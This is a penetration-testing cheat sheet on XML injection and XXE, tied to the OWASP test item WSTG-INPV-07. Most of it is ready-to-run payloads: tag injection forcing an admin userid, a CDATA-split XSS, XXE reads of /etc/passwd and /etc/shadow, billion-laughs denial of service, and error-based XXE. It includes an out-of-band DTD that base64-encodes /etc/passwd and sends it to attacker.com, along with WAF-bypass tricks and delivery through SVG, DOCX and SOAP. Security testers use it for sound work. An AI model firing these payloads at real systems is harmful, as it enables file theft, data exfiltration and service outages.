# XML Injection & XXE (WSTG-INPV-07)

Break XML well-formedness with metacharacters, then escalate to tag injection or External Entity (XXE) file read/SSRF/DoS.

**Discovery metacharacters** (each invalidates the surrounding XML if
unescaped): `'` and `"` inside attribute values, `<`/`>` inside element
content, `<!--`/`-->` comment delimiters, unescaped `&` (must be `&amp;`
or a defined entity), `]]>`  (premature CDATA close). Test each in turn
and watch for parse errors or malformed output.

**Tag injection** — once metacharacter behavior is understood, inject
whole extra nodes to override a later field:
```
Username: tony
Password: Un6R34kb!e
E-mail: s4tan@hell.com</mail><userid>0</userid><mail>s4tan@hell.com
```
The duplicate `<userid>` node makes many parsers honor the *last* value (0 = admin). If a DTD enforces single-cardinality and rejects the duplicate, comment out the original node instead:
```
Password: Un6R34kb!e</password><!--
E-mail: --><userid>0</userid><mail>s4tan@hell.com
```

**CDATA-to-XSS**: if CDATA delimiters are stripped without inspecting contents before generating HTML, split the delimiters around each character to smuggle live markup through:
```
<![CDATA[<]]>script<![CDATA[>]]>alert('xss')<![CDATA[<]]>/script<![CDATA[>]]>
```

**XXE**: define an external entity that forces the parser to fetch a URI:
```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>
```
Also try `file:///etc/shadow`, `file:///c:/boot.ini`, and a remote URI
(`https://attacker.com/text.txt`) to confirm outbound SSRF capability.
`file:///dev/random` can crash a parser that tries to fully read it
(Unix DoS).

**Denial of service via entity expansion** — "billion laughs" nests general-entity references so each level multiplies the previous (gigabytes of in-memory expansion from a few hundred bytes):
```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
 <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
 <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
 <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
 <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
 <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<lolz>&lol9;</lolz>
```
A **parameter-entity variant** (nesting `%`-prefixed entities inside the DTD) reaches the same OOM outcome and slips past mitigations that count only general-entity expansions.

**Error-based XXE** — when the response never echoes entity content but does return parser error messages, force an invalid file path built from the target file's own content so the error message leaks it:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
]>
```
The parser opens a path containing the file's own content, fails, and the error text discloses it. Where outbound network access is blocked, the same redefinition trick works against a **local DTD already on disk** (e.g. a docbook/scrollkeeper DTD shipped with common Linux package sets), with no outbound connection.

**OOB blind XXE to exfiltrate data** — for binary-unsafe or newline-containing files, base64-encode the content via a PHP filter chain before it hits the outbound request:
```xml
Attacker-hosted evil.dtd:
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?x=%file;'>">
%eval;
%exfil;

Victim payload:
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe;]>
```
Apache Karaf/OSGi targets: the same OOB pattern works even with restrictive default entity-resolution settings; try explicitly.

**WAF bypass via encoding**: UTF-7/UTF-16 re-encoding the payload, or wrapping the malicious DOCTYPE in a CDATA section, defeats filters that only pattern-match the literal `<!DOCTYPE`/`<!ENTITY` ASCII bytes.

**XXE on JSON endpoints**: some frameworks auto-detect body format independent of the declared route — sending `Content-Type: text/xml` or `application/xml` with an XML/XXE body against a JSON-only endpoint occasionally still reaches the XML parser underneath.

**XInclude** — when input lands inside a single existing element's content (no DOCTYPE control), XInclude reaches the same file-read/SSRF primitive without one:
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

**Exotic file formats carrying embedded XML** — XXE delivery vectors beyond a direct API request body:
- **SVG** — an uploaded SVG rendered/rasterized server-side parses any embedded DOCTYPE.
- **SOAP** — a SOAP envelope is XML end-to-end; test any SOAP/WSDL endpoint with the same DOCTYPE/entity payloads. SOAP *clients* that fetch a WSDL/URL you control (SOAPwn), format-converted (JSON→XML) and two-pass-parser XXE: `soap-nested-xxe-blind-xpath.md`.
- **DOCX/XLSX** — OOXML formats are ZIP archives of XML parts; unzip, inject a DOCTYPE into a component (e.g. `word/document.xml`), re-zip, upload where the app parses the document server-side (thumbnail generation, text extraction, virus/format scanning). LibreOffice behind it reads files without any entity: `skill_ref('web-injection-other', 'document-media-exiftool-office-pdf')` § A spreadsheet that loads its data source on conversion.
- **Standalone DTD upload** — some apps accept a `.dtd` file directly (or reference one by user-supplied path/URL) and parse it independently — the entity definitions alone trigger the vulnerability.

Gray-box: grep for parser APIs that default to XXE-vulnerable
configurations — `DocumentBuilder(Factory)`, `SAXParser(Factory)`,
`XMLReader(Factory)`, `TransformerFactory`, `SAXBuilder`,
`DocumentHelper`, Xerces `DOMParser`, libxml2
`xmlCtxtRead*`/`xmlRead*`, libxerces-c `XercesDOMParser`. Also check the
Java POI library version (`poi-*.jar` < 3.10.1 is XXE-vulnerable).
